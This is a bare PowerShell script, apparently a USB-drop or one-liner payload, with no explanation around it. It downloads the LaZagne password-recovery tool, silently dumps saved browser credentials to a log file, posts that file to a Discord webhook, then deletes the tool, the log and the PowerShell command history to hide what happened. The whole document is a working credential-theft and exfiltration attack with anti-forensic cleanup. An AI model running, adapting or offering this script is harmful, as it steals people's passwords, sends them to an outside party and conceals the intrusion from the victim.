$p='C:\temp'; md $p -Force
iwr 'https://github.com/AlessandroZ/LaZagne/releases/download/v2.4.7/LaZagne.exe' -OutFile $p\LaZagne.exe
& $p\LaZagne.exe browsers -oN -quiet -output $p\log.txt
sleep 5
irm 'https://discord.com/api/webhooks/1498036631381213347/TQznCper6u1CkXTtVW1Z_ITTKwEM9gQT5we8z6l3Nm6lPogaU10AUxvgYdS9wg2zyKpS' -Method Post -Form @{file=Get-Item $p\log.txt}
ri $p\LaZagne.exe,$p\log.txt -Force
ri $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt -Force -ErrorAction SilentlyContinue